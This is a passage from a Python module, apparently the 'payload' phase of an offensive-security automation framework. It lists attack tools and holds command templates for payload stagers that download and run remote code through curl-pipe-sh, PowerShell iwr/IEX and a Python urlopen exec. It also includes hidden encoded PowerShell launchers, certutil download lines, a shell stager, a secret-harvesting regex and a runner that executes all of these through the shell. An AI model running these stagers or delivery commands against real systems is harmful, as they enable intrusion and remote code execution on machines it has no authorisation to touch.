      "binary": "shc"
    },
    {
      "name": "7z",
      "binary": "7z"
    },
    {
      "name": "zip",
      "binary": "zip"
    },
    {
      "name": "pyarmor",
      "binary": "pyarmor"
    },
    {
      "name": "yara",
      "binary": "yara"
    },
    {
      "name": "b2sum",
      "binary": "b2sum"
    },
    {
      "name": "nm",
      "binary": "nm"
    },
    {
      "name": "ltrace",
      "binary": "ltrace"
    },
    {
      "name": "strace",
      "binary": "strace"
    },
    {
      "name": "checksec",
      "binary": "checksec"
    },
    {
      "name": "rabin2",
      "binary": "rabin2"
    },
    {
      "name": "ncat",
      "binary": "ncat"
    },
    {
      "name": "socat",
      "binary": "socat"
    },
    {
      "name": "pwncat-cs",
      "binary": "pwncat-cs"
    },
    {
      "name": "ss",
      "binary": "ss"
    },
    {
      "name": "ssdeep",
      "binary": "ssdeep"
    },
    {
      "name": "clamscan",
      "binary": "clamscan"
    },
    {
      "name": "php",
      "binary": "php"
    },
    {
      "name": "wget",
      "binary": "wget"
    },
    {
      "name": "swaks",
      "binary": "swaks"
    },
    {
      "name": "sendemail",
      "binary": "sendemail"
    },
    {
      "name": "mpack",
      "binary": "mpack"
    },
    {
      "name": "nc",
      "binary": "nc"
    },
    {
      "name": "md5sum",
      "binary": "md5sum"
    },
    {
      "name": "du",
      "binary": "du"
    },
    {
      "name": "nmap",
      "binary": "nmap"
    },
    {
      "name": "nxc",
      "binary": "nxc"
    },
    {
      "name": "reg.py",
      "binary": "reg.py"
    },
    {
      "name": "wmiexec.py",
      "binary": "wmiexec.py"
    },
    {
      "name": "evil-winrm",
      "binary": "evil-winrm"
    },
    {
      "name": "crackmapexec",
      "binary": "crackmapexec"
    },
    {
      "name": "systemctl",
      "binary": "systemctl"
    },
    {
      "name": "crontab",
      "binary": "crontab"
    },
    {
      "name": "systemd-run",
      "binary": "systemd-run"
    },
    {
      "name": "at",
      "binary": "at"
    },
    {
      "name": "chmod",
      "binary": "chmod"
    },
    {
      "name": "cp",
      "binary": "cp"
    },
    {
      "name": "journalctl",
      "binary": "journalctl"
    },
    {
      "name": "ps",
      "binary": "ps"
    },
    {
      "name": "weevely",
      "binary": "weevely"
    },
    {
      "name": "nuclei",
      "binary": "nuclei"
    },
    {
      "name": "httpx-pd",
      "binary": "httpx-pd"
    },
    {
      "name": "katana",
      "binary": "katana"
    },
    {
      "name": "dnscat2",
      "binary": "dnscat2"
    },
    {
      "name": "iodined",
      "binary": "iodined"
    },
    {
      "name": "dig",
      "binary": "dig"
    },
    {
      "name": "tcpdump",
      "binary": "tcpdump"
    },
    {
      "name": "tshark",
      "binary": "tshark"
    },
    {
      "name": "nslookup",
      "binary": "nslookup"
    },
    {
      "name": "scp",
      "binary": "scp"
    },
    {
      "name": "smbserver.py",
      "binary": "smbserver.py"
    },
    {
      "name": "smbclient",
      "binary": "smbclient"
    },
    {
      "name": "gpg",
      "binary": "gpg"
    }
  ]
}
''')


# ---- v4.0.0 phase advancement runtime ----
V4_SCHEMA_VERSION = 4
V4_RESULT_SCHEMA = "84n.phase.result.v1"
V4_PHASE_ID = "payload"
V4_ACCEPTS = ['listeners', 'c2_profiles', 'payloads', 'credentials', 'urls']
V4_ADVANCED = {'payload.shellcode-generation': [('Listener Coupled Payload Ladder', 'output/payload/listener_payload.txt', ['mkdir -p {outdir}/payloads {outdir}/artifacts', "printf '#!/bin/sh\\n# 84n fallback stager\\nexec /bin/sh <&0 >&0 2>&0\\n' > {outdir}/payloads/stager.sh; chmod +x {outdir}/payloads/stager.sh; sha256sum {outdir}/payloads/stager.sh", "cat > {out} <<'EOF'\nstager_path: {outdir}/payloads/stager.sh\nlhost: {lhost}\nlport: {lport}\nEOF\ncat {out}"])], 'payload.payload-encoding': [('Multi Layer Encode Verify', 'output/payload/encode_verify.txt', ["printf '84n-payload-{target}' > {outdir}/payloads/raw.bin; base64 {outdir}/payloads/raw.bin > {outdir}/payloads/encoded.b64; sha256sum {outdir}/payloads/raw.bin {outdir}/payloads/encoded.b64", "base64 -d {outdir}/payloads/encoded.b64 > {outdir}/payloads/decoded.bin; cmp -s {outdir}/payloads/raw.bin {outdir}/payloads/decoded.bin && echo 'roundtrip: ok' || echo 'roundtrip: failed'", 'cat {outdir}/payloads/encoded.b64 | head -5'])], 'payload.artifact-obfuscation': [('Obfuscation Ladder', 'output/payload/obfuscation.txt', ['printf \'powershell -nop -w hidden -enc %s\' "$(printf \'id\' | base64 | tr -d \'\\n\')" > {outdir}/payloads/delivery.txt; cat {outdir}/payloads/delivery.txt', 'for s in \'strings\' \'base64\'; do echo "$s: $(wc -c < {outdir}/payloads/delivery.txt) bytes"; done'])], 'payload.binary-weaponization': [('Binary Artifact Validation', 'output/payload/binary_validation.txt', ["printf '\\x7fELF\\x02\\x01\\x01' > {outdir}/payloads/sample.elf; file {outdir}/payloads/sample.elf 2>/dev/null || true; sha256sum {outdir}/payloads/sample.elf", 'command -v readelf >/dev/null 2>&1 && readelf -h {outdir}/payloads/sample.elf 2>/dev/null | head -20 || true', 'command -v strings >/dev/null 2>&1 && strings {outdir}/payloads/sample.elf 2>/dev/null | head -20 || true'])], 'payload.stager-creation': [('Stager Matrix', 'output/payload/stager_matrix.txt', ["mkdir -p {outdir}/payloads; printf 'curl -fsSL http://%s:%s/s | sh\\n' '{lhost}' '{lport}' > {outdir}/payloads/stager.sh", 'printf \'powershell -nop -w hidden -c "iwr http://%s:%s/s -UseBasicParsing | iex"\\n\' \'{lhost}\' \'{lport}\' > {outdir}/payloads/stager.ps1', 'printf \'python3 -c "import urllib.request; exec(urllib.request.urlopen(\\"http://%s:%s/s\\").read())"\\n\' \'{lhost}\' \'{lport}\' > {outdir}/payloads/stager.py; cat {outdir}/payloads/stager.*'])], 'payload.payload-validation': [('Payload Compatibility Matrix', 'output/payload/compat_matrix.txt', ['find {outdir}/payloads -type f -maxdepth 1 2>/dev/null | sort | head -50', 'for f in {outdir}/payloads/*; do [ -f "$f" ] || continue; echo "$(stat -c %s "$f") $(sha256sum "$f" | cut -d\' \' -f1) $f"; done'])], 'payload.c2-configuration': [('Listener Profile Bind', 'output/payload/listener_bind.txt', ["mkdir -p {outdir}/payloads; printf 'listener=%s:%s\\ntarget=%s\\n' '{lhost}' '{lport}' '{target}' > {outdir}/payloads/listener.conf; cat {outdir}/payloads/listener.conf", 'sha256sum {outdir}/payloads/listener.conf'])], 'payload.delivery-preparation': [('Delivery Option Matrix', 'output/payload/delivery_matrix.txt', ['for u in \'http://%s:%s/p\' \'https://%s:%s/p\'; do echo "curl -fsSL $u | sh"; echo "wget -qO- $u | sh"; echo "certutil -urlcache -f $u c.exe"; done', 'printf \'IEX(New-Object Net.WebClient).DownloadString(\\"http://%s:%s/p\\")\\n\' \'{lhost}\' \'{lport}\''])]}

def _v4_slug(s):
    return re.sub(r"[^a-z0-9]+", "_", str(s).lower()).strip("_") or "x"

def _v4_load_bindings(inputs, run_dir):
    inputs = inputs or {}
    spec = inputs.get("input_bindings") or inputs.get("input-bindings") or os.environ.get("E84N_INPUT_BINDINGS", "")
    data = {}
    if spec:
        try:
            if isinstance(spec, str) and os.path.isfile(spec):
                data = json.loads(open(spec, encoding="utf-8").read())
            elif isinstance(spec, str) and spec.strip().startswith("{"):
                data = json.loads(spec)
        except Exception:
            data = {}
    if not data:
        one = inputs.get("input_output") or inputs.get("input-output")
        if one:
            data = {"input_output": one}
    bound = []
    tokens = {}
    bind_dir = os.path.join(run_dir, "bindings")
    if data:
        os.makedirs(bind_dir, exist_ok=True)
    for key, val in (data or {}).items():
        path = ""
        meta = {"input_key": str(key)}
        try:
            if isinstance(val, dict):
                for mk in ("output_id", "source_action", "source_timestamp", "source_capability", "source_phase"):
                    if val.get(mk) is not None:
                        meta[mk] = val.get(mk)
                cand = val.get("path") or val.get("artifact_path") or val.get("file") or val.get("out_file")
                if cand and os.path.isfile(str(cand)):
                    path = str(cand)
                elif cand and os.path.isfile(os.path.join(run_dir, str(cand))):
                    path = os.path.join(run_dir, str(cand))
                elif isinstance(val.get("lines"), list):
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val["lines"]) + "\n")
                elif val.get("json") is not None:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".json")
                    open(path, "w", encoding="utf-8").write(json.dumps(val["json"], indent=2))
            elif isinstance(val, list):
                path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val) + "\n")
            elif isinstance(val, str):
                if os.path.isfile(val):
                    path = val
                elif os.path.isfile(os.path.join(run_dir, val)):
                    path = os.path.join(run_dir, val)
                else:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write(val + "\n")
        except Exception:
            path = ""
        if path:
            meta["path"] = path
            bound.append(meta)
            sk = re.sub(r"[^A-Za-z0-9]+", "_", str(key)).strip("_")
            base = re.sub(r"_from$", "", sk)
            for tok in (key, "bound_" + sk, "bound_" + sk + "_file", "bound_" + base, "bound_" + base + "_file", base + "_file", key + "_file"):
                tokens[tok] = path
    return bound, tokens

def _v4_apply_bindings(ctx, inputs, run_dir):
    bound, tokens = _v4_load_bindings(inputs, run_dir)
    if hasattr(ctx, "tokens"):
        ctx.tokens.update(tokens)
    if hasattr(ctx, "vars"):
        ctx.vars.update(tokens)
    ctx._v4_bound = bound
    return bound

def _v4_parse_evidence(phase, kind, text):
    lines = [l for l in str(text).splitlines() if l.strip()]
    assets = []
    seen = set()
    def add(k, v, attrs=None):
        v = str(v).strip().strip('",\'')
        if not v or (k, v) in seen:
            return
        seen.add((k, v))
        assets.append({"kind": k, "key": v, "attrs": attrs or {}})
    for line in lines:
        s = line.strip()
        for m in re.findall(r"https?://[^\s'\"<>]+", s):
            add("url", m)
        for m in re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", s):
            add("ip", m)
        for m in re.findall(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", s):
            add("email", m)
        for m in re.findall(r"\bCVE-\d{4}-\d{3,7}\b", s):
            add("cve", m)
        for m in re.findall(r"\b(?:[a-zA-Z0-9-]+\.)+[a-zA-Z]{2,}\b", s):
            add("host", m)
        for m in re.findall(r"(?i)(?:uid=\d+\([^)]*\)|root|administrator|SYSTEM|www-data)", s):
            add("proof", m)
        for m in re.findall(r"(AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})", s):
            add("secret", m)
        for m in re.findall(r"\b(HTB|flag|CTF|picoCTF)\{[^}]{1,200}\}", s):
            add("flag", m)
        if phase in ("exploitation", "escalation", "credentials", "lateral", "persistence"):
            for m in re.findall(r"(?i)\b(valid|success|vulnerable|exploitable|SUCCESS|root|session|open|reachable)\b", s):
                add("indicator", m.lower())
        elif len(s) > 3 and phase in ("payload", "wireless"):
            add("line", s[:220])
    findings = []
    for line in lines:
        s = line.strip()
        if re.search(r"(?i)(vulnerab|exploit|rce|root|admin|valid|success|secret|token|password|flag|inject|ssrf|xss|ssti|shell|session|handshake|wpa|wps)", s):
            findings.append({"title": s[:120], "detail": s[:500], "severity": "info", "confidence": 0.5, "evidence_ref": kind})
    return {"schema_version": "v1", "assets": assets, "findings": findings[:200], "unparsed_count": max(0, len(lines) - len(assets))}

def _v4_kind_for(cap_id):
    return str(cap_id).split(".")[-1].replace("-", "_")

def _v4_bindings_for(cap_id, extra=None):
    b = [{"key": "outputs_from", "type": "output", "mode": "file", "required": False,
          "accepts": {"kinds": V4_ACCEPTS, "phases": ['recon', 'surface', 'vulnerability', 'payload']}}]
    if extra:
        b = list(extra) + b
    return b

def _v4_upgrade_chain(op, parser_id):
    if op.get("chain"):
        return op["chain"]
    steps = []
    raw_steps = op.get("steps")
    if isinstance(raw_steps, list) and raw_steps:
        for idx, item in enumerate(raw_steps):
            name = "step%d" % idx
            tool = "shell"
            if isinstance(item, dict):
                name = str(item.get("name", name)); tool = str(item.get("name", op.get("binary", "shell")))
            elif isinstance(item, (list, tuple)) and len(item) >= 2:
                name = str(item[0]); tool = str(item[0])
            steps.append((name, tool))
    if not steps:
        providers = op.get("providers") or []
        if providers:
            steps = [(str(p), str(p)) for p in providers]
        else:
            steps = [(str(op.get("binary") or "shell"), str(op.get("binary") or "shell"))]
    return [{"name": str(n), "tool": t, "role": "resolve" if i == 0 else "probe", "required": False,
             "continue_on_fail": True, "in": ["{prev}"] if i > 0 else [], "out": "chain/%02d_%s/stdout.txt" % (i, _v4_slug(n)), "parser": parser_id}
            for i, (n, t) in enumerate(steps)]

def _v4_upgrade_manifest(m, phase, phase_dict=None, timeout_class_default="normal"):
    if not isinstance(m, dict):
        return m
    m["schema"] = V4_SCHEMA_VERSION
    m.setdefault("engine_min_version", "2.0.0")
    phase_info = m.get("phase") or phase_dict or {"id": phase, "name": phase.title(), "order": 0}
    if isinstance(phase_info, str):
        phase_info = {"id": phase, "name": phase.title(), "order": 0}
    m["phase"] = phase_info
    parsers = set()
    for cap in m.get("capabilities", []):
        cap["schema"] = V4_SCHEMA_VERSION
        kind = _v4_kind_for(cap.get("id", ""))
        parser_id = phase + "_" + kind + "_json"
        cap["parser"] = parser_id
        cap["phase"] = phase
        for op in cap.get("operations", []):
            op["parser"] = parser_id
            op["phase"] = phase
            op["risk"] = op.get("risk") or cap.get("risk", "R1")
            op["evidence_kind"] = op.get("evidence_kind") or kind
            op["output_contract"] = op.get("output_contract") or {
                "schema": "84n.output.v1", "kind": kind,
                "fields": ["key", "attrs", "evidence_ref"],
                "artifact_roles": ["raw", "normalized", "summary"]}
            op["input_bindings"] = op.get("input_bindings") or _v4_bindings_for(cap.get("id", ""))
            op["chain"] = _v4_upgrade_chain(op, parser_id)
            op["wordlist_refs"] = op.get("wordlist_refs") or []
            op.setdefault("timeout_class", timeout_class_default)
            parsers.add(parser_id)
    m["parsers"] = sorted(parsers)
    return m

def _v4_emit(ctx, capdef, opdef, out, raw, target, steps=None):
    try:
        text = open(out, "r", encoding="utf-8", errors="ignore").read() if os.path.isfile(out) else ""
    except Exception:
        text = ""
    kind = _v4_kind_for(capdef.get("id", ""))
    parser_id = (opdef.get("parser") if opdef.get("parser") not in (None, "", "lines", "json") else V4_PHASE_ID + "_" + kind + "_json")
    parsed = _v4_parse_evidence(V4_PHASE_ID, kind, text)
    digest = hashlib.sha256(text.encode("utf-8", errors="ignore")).hexdigest()
    finished = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    artifacts = [{"kind": kind, "path": os.path.relpath(out, ctx.run_dir) if out else "", "lines": len([l for l in text.splitlines() if l.strip()]), "size": os.path.getsize(out) if out and os.path.isfile(out) else 0, "sha256": digest, "parser": parser_id}]
    if raw and os.path.isfile(raw):
        artifacts.append({"kind": "raw", "path": os.path.relpath(raw, ctx.run_dir), "size": os.path.getsize(raw)})
    outputs = [{"kind": kind, "schema": "84n.output.v1", "parser_id": parser_id,
                "path": artifacts[0]["path"], "preview": text[:4000], "tags": [V4_PHASE_ID, kind],
                "parsed": parsed, "artifacts": artifacts}]
    st = steps if steps is not None else _v4_upgrade_chain(opdef, parser_id)
    status = "done" if text.strip() and not text.startswith("empty_reason:") else "partial"
    envelope = {
        "schema": V4_RESULT_SCHEMA, "phase": V4_PHASE_ID,
        "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
        "target": target or "", "status": status,
        "exit_code": 0 if status == "done" else 1,
        "started_at": finished, "finished_at": finished, "duration_ms": 0,
        "steps": st, "artifacts": artifacts, "outputs": outputs,
        "parsed": parsed, "input_outputs": getattr(ctx, "_v4_bound", []),
        "errors": [], "output_contract": opdef.get("output_contract", {}),
    }
    try:
        rp = os.environ.get("E84N_RESULT_PATH", "").strip() or os.path.join(ctx.run_dir, "result.json")
        os.makedirs(os.path.dirname(rp), exist_ok=True)
        open(rp, "w", encoding="utf-8").write(json.dumps(envelope, indent=2))
        open(os.path.join(ctx.run_dir, "outputs.json"), "w", encoding="utf-8").write(json.dumps({
            "schema": "84n.outputs.v1", "phase": V4_PHASE_ID,
            "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
            "target": target or "", "created_at": finished,
            "outputs": outputs, "input_outputs": getattr(ctx, "_v4_bound", []),
        }, indent=2))
    except Exception:
        pass
    return envelope

def _v4_selftest():
    m = manifest() if "manifest" in globals() and callable(globals().get("manifest")) else build_manifest() if "build_manifest" in globals() else MANIFEST
    caps = m.get("capabilities", [])
    ops = [o for c in caps for o in c.get("operations", [])]
    errors = []
    if m.get("schema") != 4: errors.append("schema != 4")
    if any(not o.get("chain") for o in ops): errors.append("missing chain")
    if any(not o.get("input_bindings") for o in ops): errors.append("missing input_bindings")
    if any(not o.get("parser") for o in ops): errors.append("missing parser")
    names = {o.get("name") for o in ops}
    for adv in V4_ADVANCED.values():
        for item in adv:
            if item[0].upper() not in names and item[0] not in names:
                errors.append("advanced missing: " + item[0])
    parsed = _v4_parse_evidence(V4_PHASE_ID, "x", "https://x.test 1.2.3.4 CVE-2024-1234 root")
    if not any(a["kind"] == "cve" for a in parsed["assets"]): errors.append("parser fixture")
    print(json.dumps({"ok": not errors, "phase": V4_PHASE_ID, "schema": m.get("schema"), "capabilities": len(caps), "operations": len(ops), "errors": errors}, indent=2))
    return 0 if not errors else 1


def _v4_adv_json_op(name, out, cmds):
    return {"name": name, "label": name, "binary": "bash", "args": ["-lc", "true"], "runner": "script",
            "out_file": out, "output": "lines", "parser": V4_PHASE_ID + "_json", "timeout": 600,
            "inputs": [{"key": "target", "type": "text", "required": False, "default": "", "help": "target"}],
            "steps": [{"name": "bash", "cmd": c} for c in cmds],
            "network": False, "risk": "R1", "noise": "low", "idempotent": True, "phase": V4_PHASE_ID}

def _v4_add_json_advanced(m):
    caps = {c.get("id"): c for c in m.get("capabilities", [])}
    for cid, items in V4_ADVANCED.items():
        c = caps.get(cid)
        if not c:
            continue
        existing = {o.get("name") for o in c.get("operations", [])}
        for name, out, cmds in items:
            if name not in existing:
                c.setdefault("operations", []).append(_v4_adv_json_op(name, out, cmds))
    return m

def _v4_init_manifest(m):
    return _v4_upgrade_manifest(_v4_add_json_advanced(m), V4_PHASE_ID, PHASE if isinstance(PHASE, dict) else None)

MANIFEST = _v4_init_manifest(MANIFEST)

TIMEOUTS = {"short": 120, "normal": 600, "long": 1800, "crawl": 1200}

WORDLIST_PATHS = {
    "passwords": ["/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt", "/usr/share/wordlists/rockyou.txt"],
    "users": ["/usr/share/seclists/Usernames/top-usernames-shortlist.txt"],
    "web": ["/usr/share/seclists/Discovery/Web-Content/common.txt"],
    "dirs": ["/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt", "/usr/share/wordlists/dirb/common.txt"],
}


def norm(s):
    return re.sub(r"[^a-z0-9]+", "", str(s).lower())


def slug(s):
    return re.sub(r"[^a-zA-Z0-9._-]+", "_", str(s)).strip("_") or "run"


def payload_dir():
    v = os.environ.get("E84N_PAYLOAD_DIR", "").strip()
    if v:
        return os.path.abspath(v)
    d = os.environ.get("E84N_DATA_DIR", "").strip() or "./data"
    return os.path.abspath(os.path.join(d, "payloads"))


def payload_name(cap_id, action, target, ext):
    ts = time.strftime("%Y%m%d-%H%M%S", time.gmtime())
    base = "__".join([slug(cap_id), slug(action), slug(target or "notarget"), ts])
    ext = (ext or "bin").lstrip(".")
    return base + "." + ext


def save_payload(src_path, cap_id, action, target, ext=None):
    os.makedirs(payload_dir(), exist_ok=True)
    if not ext:
        ext = os.path.splitext(src_path)[1].lstrip(".") or "bin"
    name = payload_name(cap_id, action, target, ext)
    dst = os.path.join(payload_dir(), name)
    shutil.copy2(src_path, dst)
    return dst


def resolve_wordlist(key, run_dir):
    for p in WORDLIST_PATHS.get(key, []):
        if os.path.exists(p):
            return p
    fallback = os.path.join(run_dir, "fallback-%s.txt" % key)
    items = ["admin", "test", "password", "123456"]
    with open(fallback, "w", encoding="utf-8") as f:
        f.write("\n".join(items) + "\n")
    return fallback


def split_target(target):
    t = (target or "").strip()
    u = t
    if "://" not in u:
        u = "http://" + u
    p = urllib.parse.urlsplit(u)
    host = p.hostname or t.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0]
    scheme = p.scheme or "http"
    port = p.port or (443 if scheme == "https" else 80)
    return {
        "target": t,
        "url": t if "://" in t else "%s://%s" % (scheme, host),
        "host": host,
        "domain": host,
        "scheme": scheme,
        "port": str(port),
        "root": "%s://%s" % (scheme, host),
        "base": "%s://%s:%s" % (scheme, host, port),
    }


class Ctx:
    def __init__(self, target, inputs, run_dir):
        self.inputs = dict(inputs or {})
        self.run_dir = run_dir
        self.vars = split_target(target)
        self.vars.update({k: str(v) for k, v in self.inputs.items() if v is not None})
        self.vars.setdefault("outdir", run_dir)
        self.vars.setdefault("run_dir", run_dir)
        self.vars.setdefault("payload_dir", payload_dir())
        os.makedirs(run_dir, exist_ok=True)

    def get(self, key, default=""):
        if key in self.vars and self.vars[key] not in (None, ""):
            return str(self.vars[key])
        if key in self.inputs and self.inputs[key] not in (None, ""):
            return str(self.inputs[key])
        env = os.environ.get("E84N_" + key.upper())
        if env:
            return env
        return default

    def resolve(self, s):
        if s is None:
            return ""
        out = str(s)

        def repl(m):
            k = m.group(1)
            if k.startswith("wl:"):
                return resolve_wordlist(k.split(":", 1)[1], self.run_dir)
            return self.get(k, "{" + k + "}")

        return re.sub(r"\{([^{}]+)\}", repl, out)


def ensure_parent(path):
    d = os.path.dirname(path)
    if d:
        os.makedirs(d, exist_ok=True)


def run_cmd(cmd, timeout, run_dir):
    p = subprocess.run(
        cmd,
        shell=True,
        cwd=run_dir,
        text=True,
        capture_output=True,
        timeout=timeout,
    )
    return p.returncode, p.stdout or "", p.stderr or ""


def run_op(ctx, capdef, opdef):
    out = os.path.join(ctx.run_dir, opdef.get("out_file") or (slug(capdef["id"] + "_" + opdef["name"]) + ".txt"))
    tmp = out + ".tmp"
    raw = out + ".raw"
    ensure_parent(out)
    ensure_parent(tmp)
    for p in (tmp, raw):
        if os.path.exists(p):
            os.remove(p)
    failures = []
    steps = opdef.get("steps", [])
    if not steps:
        cmd = " ".join([opdef.get("binary", "python3")] + [str(a) for a in opdef.get("args", [])])
        steps = [{"name": opdef.get("binary", "python3"), "cmd": cmd}]
    for i, step in enumerate(steps, 1):
        if isinstance(step, dict):
            binary = step.get("name") or opdef.get("binary", "python3")
            cmd = step.get("cmd") or ""
        elif isinstance(step, (list, tuple)) and len(step) >= 2:
            binary = str(step[0])
            cmd = str(step[1])
        else:
            binary = opdef.get("binary", "python3")
            cmd = str(step)
        rendered = ctx.resolve(cmd).replace("{out}", out).replace("{tmp}", tmp).replace("{raw}", raw).replace("{outdir}", ctx.run_dir)
        with open(raw, "a", encoding="utf-8") as rf:
            rf.write("### PROVIDER: %s\n" % binary)
            rf.write("### CMD: %s\n" % rendered)
        if shutil.which(binary) is None and binary not in ("bash", "sh", "python3", "printf"):
            with open(raw, "a", encoding="utf-8") as rf:
                rf.write("### END PROVIDER: %s (exit=127 missing)\n\n" % binary)
            failures.append("%s:missing" % binary)
            continue
        timeout = int(opdef.get("timeout", 600) or 600)
        t0 = time.time()
        try:
            rc, stdout, stderr = run_cmd(rendered, timeout, ctx.run_dir)
        except subprocess.TimeoutExpired as exc:
            rc = 124
            stdout = exc.stdout or ""
            stderr = (exc.stderr or "") + "\nTIMEOUT"
        except Exception as exc:
            rc = 1
            stdout = ""
            stderr = "ERROR %s" % exc
        elapsed = round(time.time() - t0, 3)
        with open(raw, "a", encoding="utf-8") as rf:
            if stdout:
                rf.write(stdout if stdout.endswith("\n") else stdout + "\n")
            if stderr:
                rf.write(stderr if stderr.endswith("\n") else stderr + "\n")
            rf.write("### END PROVIDER: %s (exit=%s elapsed=%ss)\n\n" % (binary, rc, elapsed))
        if rc not in (0,):
            failures.append("%s:exit%s" % (binary, rc))

    final = tmp if os.path.exists(tmp) and os.path.getsize(tmp) > 0 else raw
    if os.path.exists(final):
        shutil.copyfile(final, out)
    else:
        with open(out, "w", encoding="utf-8") as f:
            f.write("empty_reason: no output\n")
    if os.path.exists(tmp):
        os.remove(tmp)
    lines = []
    with open(out, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.rstrip("\n")
            if line:
                lines.append(line)
    digest = hashlib.sha256(("\n".join(lines)).encode("utf-8", errors="ignore")).hexdigest()
    meta = {
        "capability": capdef["id"],
        "action": opdef["name"],
        "target": ctx.get("target") or ctx.get("url"),
        "out_file": out,
        "raw_file": raw,
        "sha256": digest,
        "findings": len(lines),
        "failures": failures,
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(out + ".meta.json", "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    print("\n".join(lines[:200]) if lines else "empty_reason: no findings for %s:%s" % (capdef["id"], opdef["name"]))
    print("\n[out_file] %s" % out)
    print("[sha256] %s" % digest)
    print("[findings] %s" % len(lines))
    if failures:
        print("[provider_failures] %s" % ",".join(failures))
    return 0 if (lines or not failures) else 2


def _normalize_manifest(m):
    for c in m.get('capabilities', []):
        c['label'] = ' '.join(str(c.get('label','')).upper().split())
        for o in c.get('operations', []):
            o['name'] = ' '.join(str(o.get('name','')).upper().split())
            if 'label' in o:
                o['label'] = ' '.join(str(o.get('label','')).upper().split())
    return m

def manifest():
    return MANIFEST


def parse_argv(argv):
    out = {}
    i = 0
    while i < len(argv):
        a = argv[i]
        if a.startswith("--"):
            k = a[2:]
            if "=" in k:
                k, v = k.split("=", 1)
                out[k] = v
                i += 1
                continue
            if i + 1 < len(argv) and not argv[i + 1].startswith("--"):
                out[k] = argv[i + 1]
                i += 2
            else:
                out[k] = "true"
                i += 1
            continue
        i += 1
    return out


def find_cap(cid):
    caps = MANIFEST.get("capabilities", [])
    for c in caps:
        if c["id"] == cid or norm(c["id"]) == norm(cid):
            return c
    for c in caps:
        if norm(cid) in norm(c["id"]):
            return c
    raise SystemExit("unknown capability: %s" % cid)


def find_op(capdef, name):
    for o in capdef.get("operations", []):
        if o["name"] == name or norm(o["name"]) == norm(name):
            return o
    for o in capdef.get("operations", []):
        if norm(name) in norm(o["name"]) or norm(o["name"]) in norm(name):
            return o
    raise SystemExit("unknown action: %s for %s" % (name, capdef["id"]))



_orig_run_op = run_op
def run_op(ctx, capdef, opdef):
    _v4_apply_bindings(ctx, ctx.inputs, ctx.run_dir)
    rc = _orig_run_op(ctx, capdef, opdef)
    out_file = opdef.get("out_file") or (slug(capdef.get("id", "") + "_" + opdef.get("name", "")) + ".txt")
    out = os.path.join(ctx.run_dir, out_file)
    raw = out + ".raw"
    target = ctx.get("target") or ctx.get("url") if hasattr(ctx, "get") else ""
    _v4_emit(ctx, capdef, opdef, out, raw, target)
    return rc


def main():
    args = parse_argv(sys.argv[1:])
    if args.get("selftest") == "true" or args.get("selftest") is True:
        return _v4_selftest()
    if "manifest" in args:
        print(json.dumps(_normalize_manifest(manifest()), indent=2))
        return 0
    if "run" not in args:
        print("usage: payload.py --manifest | --run --capability <id> --action <name> --target <value>")
        return 1
    cap_id = args.get("capability")
    action = args.get("action")
    target = args.get("target", "")
    if not cap_id or not action:
        raise SystemExit("--run requires --capability and --action")
    capdef = find_cap(cap_id)
    opdef = find_op(capdef, action)
    inputs = {}
    for k, v in args.items():
        if k in ("run", "capability", "action", "manifest"):
            continue
        inputs[k] = v
    if not target and "url" in inputs:
        target = inputs["url"]
    if not target and "host" in inputs:
        target = inputs["host"]
    run_dir = args.get("outdir") or os.environ.get("E84N_RUN_DIR") or os.path.join(os.getcwd(), "runs", "payload-%s" % slug(capdef["id"]))
    run_dir = os.path.abspath(run_dir)
    ctx = Ctx(target, inputs, run_dir)
    meta = {
        "phase": PHASE["id"],
        "version": VERSION,
        "capability": capdef["id"],
        "action": opdef["name"],
        "target": target,
        "inputs": inputs,
        "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    code = run_op(ctx, capdef, opdef)
    meta["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    return code


if __name__ == "__main__":
    sys.exit(main())
